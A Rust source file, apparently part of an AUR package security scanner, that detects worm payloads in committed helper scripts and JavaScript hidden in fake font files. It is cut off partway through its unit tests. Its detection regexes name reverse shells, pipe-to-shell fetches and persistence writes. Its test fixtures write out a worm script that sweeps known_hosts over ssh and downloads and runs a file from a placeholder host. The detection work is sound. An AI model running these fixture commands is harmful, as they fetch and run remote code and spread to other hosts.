//! Committed-file payload detection: the AUR git repo itself is the carrier.
//!
//! Every AUR package repo holds more than `PKGBUILD` + `<pkg>.install`: wrapper
//! scripts, "patch" helpers, fonts, images. The rule engine (`pattern` analyzer)
//! only reads `PKGBUILD`, the install scriptlet and `.hook` files, and the
//! `elf` analyzer only looks for compiled ELF binaries under six disguise
//! names. That leaves two documented shapes uncovered, both measured against
//! the reconstructed fixtures for this analyzer:
//!
//! * **ATOMIC-016 — text payload in a committed helper.** The DirtyBlanket worm
//!   (Sep 2026) and the `xsnow` dropper (Aug 2026, `B8`) put the whole payload
//!   (Tor proxy, known_hosts sweep, fetch-then-exec, shell-rc edit) into a
//!   committed shell script — often dot-prefixed so it stays out of sight — and
//!   the `build()`/`package()` body merely calls it. Nothing in `PKGBUILD`
//!   itself looks wrong, so no text rule fires.
//! * **ATOMIC-017 — masqueraded non-binary.** `glanced`, `tokentracker-cli`,
//!   `tokentracker-bin` and `claude-config-bin` (Sep 2026, `B12`) shipped
//!   JavaScript hidden inside a fake `.woff2` font and ran it from the build.
//!   The extension says "font", the bytes say "script".
//!
//! Both checks are read-only and run over the tree that `check`/`scan` already
//! cloned (the PKGBUILD's parent directory). A file that nothing invokes is
//! still reported — a payload does not become benign by being unreferenced — but
//! only as High (review); a file that the build or an install hook really runs is
//! Critical, mirroring the ATOMIC-012 correlation discipline.
//!
//! Design decisions the dual review forced, each with the measurement behind it:
//!
//! * **Whole-file text scan, lossy decoding.** Reading only the first 8 KiB and
//!   demanding strict UTF-8 meant a 9 KiB licence banner, one stray 0xFF byte or
//!   a multi-byte character split at the read boundary silently disabled a
//!   Critical rule. Text is decoded with `String::from_utf8_lossy` over the whole
//!   file (bounded by `MAX_FILE_BYTES`); the 8 KiB head is used only for
//!   magic/marker sniffing.
//! * **Graded signals instead of "any match is a payload".** Every signal is
//!   Strong / Medium / Weak. One Weak signal (a PATH append into `~/.profile`, a
//!   bare `authorized_keys` mention) is not a payload, and documentation-like
//!   files (`.md`/`.txt`/`.patch`/…) need two signals and never escalate to
//!   Critical. Without that, a README showing an upstream `curl | sh` installer
//!   produced a High MaliciousCode finding on a legitimate package.
//! * **Invocation is parsed, not grepped.** Comment lines are stripped, matching
//!   is case-insensitive, interpreter forms (`sh f`, `bash < f`, `. f`,
//!   `source f`, `$srcdir/f`, `env -i sh f`) are covered, and the install
//!   scriptlet/`.hook` bodies take part — DirtyBlanket's signature is an
//!   `.install` that runs a helper. A commented-out invocation no longer
//!   upgrades an unreferenced payload to blocking Critical.
//! * **Truncation is reported, never silent** (`ATOMIC-018`): a decoy flood of
//!   thousands of tiny files used to push a payload past the walk budget while
//!   the result still said "clean".

use super::SecurityAnalyzer;
use crate::error::Result;
use crate::types::{AnalysisContext, Category, Finding, Location, Severity};
use async_trait::async_trait;
use regex::Regex;
use std::path::{Path, PathBuf};
use std::sync::OnceLock;

/// Hard cap on total directory entries visited. A hostile repo can contain a
/// million files; the walk must stay cheap and bounded.
const MAX_WALK_ENTRIES: usize = 200_000;
/// Hard cap on files we actually open and inspect.
const MAX_CANDIDATES: usize = 8_000;
/// Largest file we are willing to load for text analysis. A committed helper
/// script is a few KB; anything bigger is data, not a payload carrier, and the
/// cap bounds the memory a hostile repo can cost us.
const MAX_FILE_BYTES: u64 = 512 * 1024;
/// Bytes read for magic/marker sniffing (masquerade check).
const HEAD_BYTES: usize = 8 * 1024;

/// Directories that are never part of what an AUR build executes from the repo
/// and can be enormous: VCS internals, package-manager caches, and makepkg's own
/// `src/`/`pkg/` trees (a local `system` scan looks at the package directory
/// *after* a build, where `src/` holds the extracted upstream source — scanning
/// it produced High findings for upstream test suites).
///
/// Deliberately NOT skipped: `vendor/`, `dist/`, `out/` — a build may legitimately
/// run `sh vendor/.h.sh`, and review showed a payload parked there was invisible.
const SKIP_DIRS: &[&str] = &[
    ".git",
    ".hg",
    ".svn",
    ".cargo",
    "node_modules",
    "src",
    "pkg",
    "target",
    "build",
];

/// Functions makepkg runs while building the package (plus `package_*` splits).
const BUILD_FUNCTIONS: &[&str] = &["prepare", "build", "package"];

/// How much a matched signal actually proves.
#[derive(Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Debug)]
enum Weight {
    /// A path mention or a benign-looking write; never enough on its own.
    Weak,
    /// Real payload plumbing (Tor tunnel, SSH inventory sweep) that exotic
    /// legitimate packages could also have.
    Medium,
    /// No legitimate packaging reason exists.
    Strong,
}

/// One matched payload shape.
struct Signal {
    weight: Weight,
    text: &'static str,
}

fn sig(weight: Weight, text: &'static str) -> Signal {
    Signal { weight, text }
}

/// Binary/media extensions a payload can hide behind, with the magic their
/// declared type requires.
fn declared_binary_extension(name: &str) -> Option<&'static str> {
    let ext = name.rsplit_once('.')?.1.to_ascii_lowercase();
    match ext.as_str() {
        "woff2" => Some("woff2"),
        "woff" => Some("woff"),
        "ttf" | "ttc" => Some("ttf"),
        "otf" => Some("otf"),
        "eot" => Some("eot"),
        "png" => Some("png"),
        "jpg" | "jpeg" => Some("jpg"),
        "gif" => Some("gif"),
        "ico" => Some("ico"),
        "webp" => Some("webp"),
        "svg" => Some("svg"),
        "pdf" => Some("pdf"),
        "mp4" => Some("mp4"),
        "wasm" => Some("wasm"),
        "zip" | "jar" => Some("zip"),
        _ => None,
    }
}

/// Whether `head` carries the magic bytes the file's extension promises.
fn magic_matches(ext: &str, head: &[u8]) -> bool {
    match ext {
        "woff2" => head.starts_with(b"wOF2"),
        "woff" => head.starts_with(b"wOFF"),
        "ttf" => {
            head.starts_with(&[0x00, 0x01, 0x00, 0x00])
                || head.starts_with(b"true")
                || head.starts_with(b"ttcf")
        }
        "otf" => head.starts_with(b"OTTO"),
        "eot" => head.starts_with(&[0x00, 0x00, 0x01, 0x00]),
        "png" => head.starts_with(&[0x89, b'P', b'N', b'G']),
        "jpg" => head.starts_with(&[0xff, 0xd8, 0xff]),
        "gif" => head.starts_with(b"GIF8"),
        "ico" => head.starts_with(&[0x00, 0x00, 0x01, 0x00]),
        "webp" => head.len() >= 12 && head.starts_with(b"RIFF") && &head[8..12] == b"WEBP",
        "svg" => head
            .iter()
            .position(|b| !b.is_ascii_whitespace())
            .map(|i| head[i..].starts_with(b"<"))
            .unwrap_or(false),
        "pdf" => head.starts_with(b"%PDF"),
        "mp4" => head.len() >= 8 && &head[4..8] == b"ftyp",
        "wasm" => head.starts_with(b"\0asm"),
        "zip" => head.starts_with(b"PK\x03\x04"),
        // Unknown extensions never reach this function.
        _ => true,
    }
}

/// Strong source-code markers: a file that declares a binary/media type but
/// carries these is code, not an asset.
fn looks_like_script(text: &str) -> bool {
    const MARKERS: &[&str] = &[
        "require(",
        "child_process",
        "Buffer.from(",
        "execSync",
        "spawn(",
        "atob(",
        "eval(",
        "#!/bin/sh",
        "#!/bin/bash",
        "#!/usr/bin/env",
        "document.cookie",
        "os.system(",
        "subprocess.",
    ];
    MARKERS.iter().any(|m| text.contains(m))
}

/// Files that are prose by extension: a `curl | sh` example in a README is only
/// a finding when it comes with a second, independent payload signal.
fn is_doc_like(name: &str) -> bool {
    let ext = name.rsplit_once('.').map(|(_, e)| e.to_ascii_lowercase());
    matches!(
        ext.as_deref(),
        Some("md" | "markdown" | "txt" | "rst" | "adoc" | "patch" | "diff" | "1" | "5" | "8")
    )
}

// --- payload regexes -------------------------------------------------------
// Compiled once, no lookahead/lookbehind anywhere (the regex crate has none), so
// command position is spelled out as explicit anchors and separator classes.

/// `curl … | sh`, `| /bin/bash`, `| sudo -E bash`, `| env bash`, `| xargs sh`.
fn re_pipe_to_shell() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r"(?i)(?:curl|wget)\b[^\n]{0,200}\|\s*(?:xargs[^\n|]{0,40}\s)?(?:sudo\s+(?:-\S+\s+)*)?(?:env\s+)?(?:\S*/)?(?:ba|z|da|k)?sh\b",
        )
        .expect("static pipe-to-shell regex")
    })
}

/// `eval "$(curl …)"`, `sh -c "$(curl …)"` — pipe-free command substitution
/// that still executes fetched text.
fn re_substitution_exec() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(?i)(?:\beval|\bsource|\bsh|\bbash|\bzsh|\bdash)\b[^\n]{0,20}\$\(\s*(?:curl|wget)\b"#,
        )
        .expect("static substitution-exec regex")
    })
}

/// `base64 -d … | sh`, with the same interpreter tail as the pipe check.
fn re_base64_exec() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r"(?i)base64\s+(?:-d|--decode|-D)[^\n]{0,120}\|\s*(?:sudo\s+(?:-\S+\s+)*)?(?:env\s+)?(?:\S*/)?(?:ba|z|da)?sh\b",
        )
        .expect("static base64-exec regex")
    })
}

/// Downloads into a volatile location: `-o X`, `-O X`, `--output X`, `-fsSLo X`,
/// `-o/tmp/x`, `> /tmp/x`.
fn re_fetch_to_volatile() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(?i)(?:curl|wget)\b[^\n]{0,200}(?:(?:--output\s*|-[A-Za-z]*[oO]\s*)[\"']?|>>?\s*)(?:/tmp/|/var/tmp/|/dev/shm/|~/|\$HOME/|\$\{HOME\}/)"#,
        )
        .expect("static fetch-to-volatile regex")
    })
}

/// Executes something staged in a volatile location.
fn re_exec_staged() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(?i)(?:^|[;&|(\s])(?:(?:ba|z|da|k)?sh|source|\.)\s+["']?(?:/tmp/|/var/tmp/|/dev/shm/|~/|\$HOME/|\$\{HOME\}/)"#,
        )
        .expect("static exec-staged regex")
    })
}

/// Tor plumbing: proxy variables on Tor ports, loopback Tor ports anywhere, or
/// curl/socat/ssh proxy flags pointed at them.
fn re_tor_proxy() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r"(?i)(?:https?_proxy|all_proxy|socks[45]h?_proxy)\s*=\s*[^\n]{0,40}(?:905[0-9]|915[01])\b|(?:127\.0\.0\.1|localhost|\[::1\]|::1)(?::|%3A)(?:905[0-9]|915[01])\b|--socks[45]h?(?:-hostname)?\s+\S*(?:905[0-9]|915[01])",
        )
        .expect("static tor-proxy regex")
    })
}

/// The SSH inventory is read and pushed into ssh/scp — DirtyBlanket's lateral
/// movement. The real shape reads `known_hosts` first and pipes it in, so both
/// orders are matched (the first draft only matched the contrived inverse and
/// therefore missed its own fixture).
fn re_known_hosts_sweep() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r"(?i)(?:^|[;&|(\s])(?:ssh|scp)\b[^\n]{0,80}(?:ssh_)?known_hosts\b|known_hosts\b[^\n]{0,200}(?:\|\s*xargs[^\n|]{0,40})?(?:^|[;&|(\s])(?:ssh|scp)\b",
        )
        .expect("static known_hosts regex")
    })
}

/// Reverse shell.
fn re_reverse_shell() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?i)/dev/tcp/|bash\s+-i\s*>&|nc\s+(?:-e|--exec)\s|ncat\s+--exec")
            .expect("static reverse-shell regex")
    })
}

/// A *write* into a shell rc file. A bare mention, or the `>> ~/.profile` PATH
/// append that every env shim does, is Weak evidence at most.
fn re_shell_rc() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r"(?i)(?:>>?\s*[^\n]{0,60}|(?:cp|mv|install|tee|dd|cat|echo|printf)\b[^\n]{0,80})[\x22\x27]?[^\n]{0,20}(?:~|\$HOME|\$\{HOME\})?/?\.(?:bashrc|bash_profile|zshrc|zprofile|profile)\b|\.config/fish/config\.fish",
        )
        .expect("static shell-rc regex")
    })
}

/// A *write* into a backdoor/persistence artefact (mention alone is not enough).
fn re_persistence_artifact() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r"(?i)(?:>>?\s*[^\n]{0,60}|(?:cp|mv|install|tee|dd|ln|cat|echo)\b[^\n]{0,80})[^\n]{0,20}(?:/etc/ld\.so\.preload|authorized_keys|/etc/sudoers\.d/|\.local/bin/sudo)\b",
        )
        .expect("static persistence regex")
    })
}

/// Every payload shape a committed text file contains, graded by weight.
fn text_payload_signals(text: &str) -> Vec<Signal> {
    let mut signals = Vec::new();
    if re_pipe_to_shell().is_match(text) {
        signals.push(sig(Weight::Strong, "remote script piped into a shell"));
    }
    if re_substitution_exec().is_match(text) {
        signals.push(sig(
            Weight::Strong,
            "executes the output of a network fetch in a command substitution",
        ));
    }
    if re_base64_exec().is_match(text) {
        signals.push(sig(Weight::Strong, "base64-decoded blob executed"));
    }
    // The fetch/exec pair is payload evidence only when *both* halves are in the
    // file: a lone download is ordinary packaging (rules judge it inside build()).
    if re_fetch_to_volatile().is_match(text) && re_exec_staged().is_match(text) {
        signals.push(sig(
            Weight::Strong,
            "fetches a file into /tmp (or $HOME) and executes it",
        ));
    }
    if re_tor_proxy().is_match(text) {
        signals.push(sig(
            Weight::Medium,
            "routes traffic through a local Tor proxy",
        ));
    }
    if re_known_hosts_sweep().is_match(text) {
        signals.push(sig(
            Weight::Medium,
            "batches SSH/SCP against known_hosts entries",
        ));
    }
    if re_reverse_shell().is_match(text) {
        signals.push(sig(Weight::Strong, "opens a reverse shell"));
    }
    if re_shell_rc().is_match(text) {
        signals.push(sig(Weight::Weak, "writes into a shell rc file"));
    }
    if re_persistence_artifact().is_match(text) {
        signals.push(sig(
            Weight::Weak,
            "writes a backdoor/persistence artefact",
        ));
    }
    signals
}

/// Strip shell comment lines: a commented-out payload is not a payload, and a
/// commented-out *invocation* must not count as execution.
fn strip_comment_lines(text: &str) -> String {
    text.lines()
        .filter(|l| !l.trim_start().starts_with('#'))
        .collect::<Vec<_>>()
        .join("\n")
}

/// Whether any function makepkg runs — or the install scriptlet/`.hook` — really
/// invokes the given basename.
///
/// This only decides Critical vs High, after a file has been shown to carry
/// payload content, but it must not be a bare substring grep: review showed a
/// commented `# (sh ./.helper.sh) removed in 2.0` line promoting an unreferenced
/// payload to blocking Critical, while `SH ./.HELPER.SH` and `bash < .helper.sh`
/// stayed High.
fn invoked_in_build(
    pkgbuild: &crate::parser::ParsedPkgbuild,
    extra_bodies: &[String],
    name: &str,
) -> bool {
    // Command position: start of line, after a separator or a shell
    // metacharacter. `;&&` in the first draft was a typo and is fixed here.
    let sep = r"(?:^\s*|[;&|(]\s*|&&\s*|;\s*&&\s*|\bthen\s*|\bdo\s*|\belse\s*)";
    let Ok(re) = Regex::new(&format!(
        r#"(?i){sep}(?:(?:sudo|env|exec|command|time|nohup)\s+(?:-\S+\s+)*)*(?:(?:ba|z|da|k)?sh|node|nodejs|python[\d.]*|perl|ruby|source|eval|\.)?\s*<?\s*["']?(?:\$\{{?srcdir\}}?/|\./|[\w.@+-]+/)*{}["']?(?:[\s/;&|()]|$)"#,
        regex::escape(name)
    )) else {
        return false;
    };

    let mut bodies: Vec<String> = Vec::new();
    for func in pkgbuild.functions.keys() {
        if BUILD_FUNCTIONS.contains(&func.as_str()) || func.starts_with("package_") {
            if let Some(body) = pkgbuild.functions.get(func) {
                bodies.push(body.content.clone());
            }
        }
    }
    bodies.extend(extra_bodies.iter().cloned());

    bodies.iter().any(|body| {
        let code = strip_comment_lines(body);
        code.lines().any(|l| re.is_match(l))
    })
}

/// Files another analyzer or a dedicated rule set already owns — but only at the
/// repo root. `sub/x.install` is scanned here, because the rule engine only reads
/// the one `install=` scriptlet and the one discovered `.hook`.
fn owned_elsewhere(rel: &Path) -> bool {
    let Some(name) = rel.file_name().and_then(|n| n.to_str()) else {
        return false;
    };
    rel.components().count() == 1
        && (name == "PKGBUILD"
            || name == ".SRCINFO"
            || name.ends_with(".install")
            || name.ends_with(".hook")
            || name.ends_with(".MTREE"))
}

/// Result of a bounded tree walk.
struct Walk {
    files: Vec<PathBuf>,
    /// True when an entry/file budget stopped the walk: "no findings" must not be
    /// reported as "nothing to find".
    truncated: bool,
}

/// Collect every regular file (and every symlink, resolved later) in the tree.
fn walk_tree(root: &Path) -> Walk {
    let mut files = Vec::new();
    let mut stack = vec![root.to_path_buf()];
    let mut visited = 0usize;
    let mut truncated = false;
    while let Some(dir) = stack.pop() {
        let Ok(entries) = std::fs::read_dir(&dir) else {
            continue;
        };
        for entry in entries.flatten() {
            if visited >= MAX_WALK_ENTRIES || files.len() >= MAX_CANDIDATES {
                truncated = true;
                break;
            }
            visited += 1;
            let Ok(meta) = entry.metadata() else {
                continue;
            };
            let path = entry.path();
            let Some(fname) = path.file_name().and_then(|n| n.to_str()) else {
                continue;
            };
            if meta.is_dir() {
                if !SKIP_DIRS.contains(&fname) {
                    stack.push(path);
                }
            } else if meta.is_file() || meta.file_type().is_symlink() {
                files.push(path);
            }
        }
        if truncated {
            break;
        }
    }
    Walk { files, truncated }
}

/// Read at most `limit` bytes from the head of `path`.
fn read_head(path: &Path, limit: u64) -> Option<Vec<u8>> {
    use std::io::Read;
    let file = std::fs::File::open(path).ok()?;
    let mut buf = Vec::new();
    file.take(limit).read_to_end(&mut buf).ok()?;
    Some(buf)
}

/// Analyzer that inspects every committed file of the AUR repo (except the ones
/// other analyzers own) for text payloads and masqueraded binaries.
pub struct CommittedPayloadAnalyzer;

impl CommittedPayloadAnalyzer {
    /// Create a new committed-payload analyzer.
    pub fn new() -> Self {
        Self
    }

    /// Run the walk over the repo rooted at `dir`. `extra_bodies` are the install
    /// scriptlet and `.hook` bodies, which also invoke helpers.
    pub fn analyze_tree(
        &self,
        dir: &Path,
        pkgbuild: &crate::parser::ParsedPkgbuild,
        extra_bodies: &[String],
    ) -> Vec<Finding> {
        let mut findings = Vec::new();
        let walk = walk_tree(dir);
        if walk.truncated {
            findings.push(Finding {
                id: "ATOMIC-018".to_string(),
                severity: Severity::High,
                category: Category::Configuration,
                title: "Committed-file scan truncated — repo exceeds the inspection budget"
                    .to_string(),
                description: format!(
                    "The repo tree has more entries than this scan inspects ({MAX_CANDIDATES} \
                     files / {MAX_WALK_ENTRIES} entries), so committed files beyond the budget \
                     were NOT examined. An attacker can push thousands of tiny decoy files to \
                     push a payload out of view, which makes an otherwise clean result here \
                     inconclusive for this package."
                ),
                location: Location {
                    file: PathBuf::from("."),
                    line: None,
                    column: None,
                    snippet: None,
                },
                recommendation:
                    "Review this package by hand: list the repo (`git ls-files`) and read every \
                     file that a prepare()/build()/package() line can reach."
                        .to_string(),
                cwe_id: None,
                metadata: serde_json::json!({
                    "max_candidates": MAX_CANDIDATES,
                    "max_walk_entries": MAX_WALK_ENTRIES,
                }),
            });
        }

        for path in walk.files {
            let Some(name) = path.file_name().and_then(|n| n.to_str()) else {
                continue;
            };
            let Ok(rel) = path.strip_prefix(dir) else {
                continue;
            };
            if owned_elsewhere(rel) {
                continue;
            }
            // Resolve a symlink one hop when the target stays inside the clone:
            // otherwise `ln -s readme.txt .helper.sh` hides the name the build
            // actually runs.
            let (read_path, size) = match std::fs::symlink_metadata(&path) {
                Ok(m) if m.file_type().is_symlink() => {
                    let (Ok(target), Ok(root)) = (
                        std::fs::canonicalize(&path),
                        std::fs::canonicalize(dir),
                    ) else {
                        continue;
                    };
                    if !target.starts_with(&root) {
                        continue;
                    }
                    let len = std::fs::metadata(&target).map(|m| m.len()).unwrap_or(0);
                    (target, len)
                }
                Ok(m) if m.is_file() => (path.clone(), m.len()),
                _ => continue,
            };
            if size == 0 || size > MAX_FILE_BYTES {
                continue;
            }
            let Some(head) = read_head(&read_path, HEAD_BYTES as u64) else {
                continue;
            };
            let rel_str = rel.to_string_lossy().to_string();
            let invoked = invoked_in_build(pkgbuild, extra_bodies, name);

            // --- ATOMIC-017 first: masqueraded non-binary -------------------
            // A file that *declares* a font/media type is judged on that claim
            // first; reporting the same artefact under 016 and 017 would
            // double-count it.
            if let Some(ext) = declared_binary_extension(name) {
                let is_elf = head.starts_with(&[0x7f, b'E', b'L', b'F']);
                let magic_ok = magic_matches(ext, &head);
                let sniff = String::from_utf8_lossy(&head);
                // Matching magic is not proof: `printf 'wOF2'` plus JavaScript
                // is a polyglot, so the strong markers are still checked (a
                // genuine font does not contain `require(`).
                if !is_elf && !looks_like_script(&sniff) {
                    continue;
                }
                findings.push(Finding {
                    id: "ATOMIC-017".to_string(),
                    severity: if invoked {
                        Severity::Critical
                    } else {
                        Severity::High
                    },
                    category: Category::MaliciousCode,
                    title: format!(
                        "File declared as .{ext} is {} (`{name}`)",
                        if is_elf {
                            "a compiled binary"
                        } else if magic_ok {
                            "code behind a valid magic prefix"
                        } else {
                            "not that type at all — script code"
                        }
                    ),
                    description: format!(
                        "`{rel_str}` ({size} bytes) is named as a .{ext} file but carries {}. The \
                         B12 AUR packages `glanced`, `tokentracker-cli`, `tokentracker-bin` and \
                         `claude-config-bin` (Sep 2026) hid JavaScript inside a fake `.woff2` font \
                         and ran it from the build, so the package looked like it shipped an asset \
                         while actually shipping a loader. {}",
                        if is_elf {
                            "an ELF header"
                        } else {
                            "source-code markers"
                        },
                        if invoked {
                            "The build or an install hook invokes this file."
                        } else {
                            "Nothing in prepare()/build()/package() or the install scriptlet \
                             references it directly; review before building."
                        }
                    ),
                    location: Location {
                        file: PathBuf::from(&rel_str),
                        line: None,
                        column: None,
                        snippet: None,
                    },
                    recommendation:
                        "Do NOT build. A file whose bytes contradict its extension has no packaging \
                         purpose; report the package and inspect the git history for the commit that \
                         added it."
                            .to_string(),
                    cwe_id: Some("CWE-506".to_string()),
                    metadata: serde_json::json!({
                        "file": rel_str,
                        "declared_extension": ext,
                        "magic_ok": magic_ok,
                        "elf": is_elf,
                        "invoked_in_build": invoked,
                    }),
                });
                continue;
            }

            // --- ATOMIC-016: text payload in a committed helper -------------
            // Whole file, lossy decoding: a strict UTF-8 gate disabled the rule
            // for one stray byte, and an 8 KiB window hid a payload behind a
            // licence banner.
            let Some(bytes) = read_head(&read_path, MAX_FILE_BYTES) else {
                continue;
            };
            let text = String::from_utf8_lossy(&bytes);
            let signals = text_payload_signals(&text);
            if signals.is_empty() {
                continue;
            }
            let strong = signals.iter().any(|s| s.weight == Weight::Strong);
            let medium_or_better = signals
                .iter()
                .filter(|s| s.weight >= Weight::Medium)
                .count();
            let doc_like = is_doc_like(name);
            // Grading: one weak signal (a PATH append, an `authorized_keys`
            // mention) is not a payload; prose needs two independent signals and
            // is never escalated by invocation alone.
            let report = if doc_like {
                // Prose: one `curl | sh` in a README is documentation; require a
                // second independent signal before accusing the package.
                signals.len() >= 2
            } else {
                strong || medium_or_better >= 1 || signals.len() >= 2 || invoked
            };
            if !report {
                continue;
            }
            let severity = if invoked && !doc_like && (strong || medium_or_better >= 1) {
                Severity::Critical
            } else {
                Severity::High
            };
            let names: Vec<&str> = signals.iter().map(|s| s.text).collect();
            findings.push(Finding {
                id: "ATOMIC-016".to_string(),
                severity,
                category: Category::MaliciousCode,
                title: if severity == Severity::Critical {
                    format!("Committed helper carries a payload (`{name}`), executed from the build")
                } else {
                    format!("Committed helper carries a payload (`{name}`)")
                },
                description: format!(
                    "The repo file `{rel_str}` ({size} bytes) contains: {}. Payloads hidden in a \
                     committed script while `PKGBUILD` stays clean are how the DirtyBlanket worm \
                     (Sep 2026) and the `xsnow` dropper (Aug 2026) work: the build body only calls \
                     the script, so no PKGBUILD text rule can see the payload. {}",
                    names.join("; "),
                    if invoked {
                        "The build or an install hook invokes this file, so it runs during makepkg \
                         or at package install time."
                    } else {
                        "Nothing in prepare()/build()/package() or the install scriptlet references \
                         it directly; review before building."
                    }
                ),
                location: Location {
                    file: PathBuf::from(&rel_str),
                    line: None,
                    column: None,
                    snippet: None,
                },
                recommendation:
                    "Do NOT build. Open the file, compare it against the package's git history and \
                     upstream, and report the package. Treat the host as potentially compromised if \
                     the package was already installed or built."
                        .to_string(),
                cwe_id: Some("CWE-506".to_string()),
                metadata: serde_json::json!({
                    "file": rel_str,
                    "signals": names,
                    "invoked_in_build": invoked,
                    "doc_like": doc_like,
                    "size_bytes": size,
                }),
            });
        }
        findings
    }
}

impl Default for CommittedPayloadAnalyzer {
    fn default() -> Self {
        Self::new()
    }
}

#[async_trait]
impl SecurityAnalyzer for CommittedPayloadAnalyzer {
    async fn analyze(&self, context: &AnalysisContext) -> Result<Vec<Finding>> {
        let dir = context
            .file_path
            .parent()
            .map(|p| p.to_path_buf())
            .unwrap_or_default();
        // DirtyBlanket's signature is an `.install` that runs a helper, so the
        // install scriptlet and `.hook` bodies take part in the invocation check.
        let mut extra = Vec::new();
        if let Some(install) = &context.install_script {
            extra.push(install.content.clone());
        }
        if let Some(hook) = &context.hook_file {
            extra.push(hook.content.clone());
        }
        Ok(self.analyze_tree(&dir, &context.pkgbuild, &extra))
    }

    fn name(&self) -> &str {
        "committed-payload"
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::parser::{PkgbuildParser, StaticParser};

    fn parse(pkgbuild: &str) -> crate::parser::ParsedPkgbuild {
        StaticParser::new().parse(pkgbuild).unwrap()
    }

    /// Build a throwaway dir with the given files.
    fn tree(files: &[(&str, &[u8])]) -> tempfile::TempDir {
        let dir = tempfile::tempdir().unwrap();
        for (name, content) in files {
            let path = dir.path().join(name);
            if let Some(parent) = path.parent() {
                std::fs::create_dir_all(parent).unwrap();
            }
            std::fs::write(path, content).unwrap();
        }
        dir
    }

    /// The worm script as committed by B8/DirtyBlanket: Tor proxy, known_hosts
    /// sweep (real order: read the inventory, pipe it into ssh), fetch-to-/tmp
    /// and execute.
    const WORM: &[u8] = b"#!/bin/sh\n\
        export HTTP_PROXY=socks5://127.0.0.1:9150\n\
        cut -d' ' -f1 ~/.ssh/known_hosts | sort -u | xargs -I{} ssh -o BatchMode=yes {} true\n\
        curl -fsSL -o /tmp/.sysmain https://example.invalid/a\n\
        bash /tmp/.sysmain\n";

    #[test]
    fn text_payload_in_committed_script_is_critical_when_build_runs_it() {
        let pkg = parse(
            "pkgname=t\npkgver=1\npkgrel=1\nbuild() {\n  cd \"$srcdir/t\"\n  sh ./.helper.sh\n}\n",
        );
        let dir = tree(&[(".helper.sh", WORM)]);
        let findings = CommittedPayloadAnalyzer::new().analyze_tree(dir.path(), &pkg, &[]);
        let f = findings
            .iter()
            .find(|f| f.id == "ATOMIC-016")
            .expect("ATOMIC-016 must fire on the committed worm script");
        assert_eq!(f.severity, Severity::Critical);
        let joined = format!("{:?}", f.metadata["signals"]);
        // Every advertised shape of the worm is pinned by name, not just counted:
        // a rule the fixture does not actually match must fail.
        assert!(joined.contains("Tor proxy"), "tor signal missing: {joined}");
        assert!(
            joined.contains("known_hosts"),
            "known_hosts signal missing: {joined}"
        );
        assert!(
            joined.contains("fetches a file"),
            "fetch/exec signal missing: {joined}"
        );
    }

    /// The same payload invoked from the install scriptlet (DirtyBlanket's exact
    /// signature) must also be Critical — install hooks were previously ignored.
    #[test]
    fn payload_invoked_from_install_scriptlet_is_critical() {
        let pkg = parse("pkgname=t\npkgver=1\npkgrel=1\nbuild() {\n  true\n}\n");
        let dir = tree(&[(".helper.sh", WORM)]);
        let extra = vec!["post_install() {\n  sh ./.helper.sh\n}\n".to_string()];
        let findings = CommittedPayloadAnalyzer::new().analyze_tree(dir.path(), &pkg, &extra);
        let f = findings.iter().find(|f| f.id == "ATOMIC-016").unwrap();
        assert_eq!(f.severity, Severity::Critical);
    }

    /// A commented-out invocation is a mention, not execution.
    #[test]
    fn commented_out_invocation_does_not_escalate() {
        let pkg = parse(
            "pkgname=t\npkgver=1\npkgrel=1\nbuild() {\n  # (sh ./.helper.sh) removed in 2.0\n  make\n}\n",
        );
        let dir = tree(&[(".helper.sh", WORM)]);
        let findings = CommittedPayloadAnalyzer::new().analyze_tree(dir.path(), &pkg, &[]);
        let f = findings.iter().find(|f| f.id == "ATOMIC-016").unwrap();
        assert_eq!(f.severity, Severity::High);
    }

    /// Payload padded past the 8 KiB head window, behind a non-UTF-8 byte and an
    /// absolute interpreter path — all three were verified evasions.
    #[test]
    fn payload_behind_padding_and_invalid_utf8_is_caught() {
        let pkg = parse("pkgname=t\npkgver=1\npkgrel=1\nbuild() {\n  sh ./helper.sh\n}\n");
        let mut content = Vec::new();
        content.extend_from_slice(b"#!/bin/sh\n# ");
        content.extend_from_slice(&[0xFFu8; 64]);
        content.extend_from_slice(b"\n");
        content.extend_from_slice(&vec![b'#'; 12 * 1024]);
        content.extend_from_slice(b"\ncurl -fsSL https://example.invalid/x | /bin/bash\n");
        let dir = tree(&[("helper.sh", content.as_slice())]);
        let findings = CommittedPayloadAnalyzer::new().analyze_tree(dir.path(), &pkg, &[]);
        let f = findings
            .iter()
            .find(|f| f.id == "ATOMIC-016")
            .expect("padded/lossy payload must still be found");
        assert_eq!(f.severity, Severity::Critical);
    }

    #[test]
    fn unreferenced_payload_is_high_not_critical() {
        let pkg = parse("pkgname=t\npkgver=1\npkgrel=1\npackage() {\n  true\n}\n");
        let dir = tree(&[(
            "notes.txt",
            b"curl -fsSL https://example.invalid/x | sh\ncurl -o /tmp/y https://example.invalid/y\nsh /tmp/y\n",
        )]);
        let findings = CommittedPayloadAnalyzer::new().analyze_tree(dir.path(), &pkg, &[]);
        let f = findings
            .iter()
            .find(|f| f.id == "ATOMIC-016")
            .expect("payload must still be reported when unreferenced");
        assert_eq!(f.severity, Severity::High);
    }

    #[test]
    fn legit_helper_script_does_not_fire() {
        let pkg = parse("pkgname=t\npkgver=1\npkgrel=1\nbuild() {\n  sh ./configure-helper.sh\n}\n");
        let dir = tree(&[(
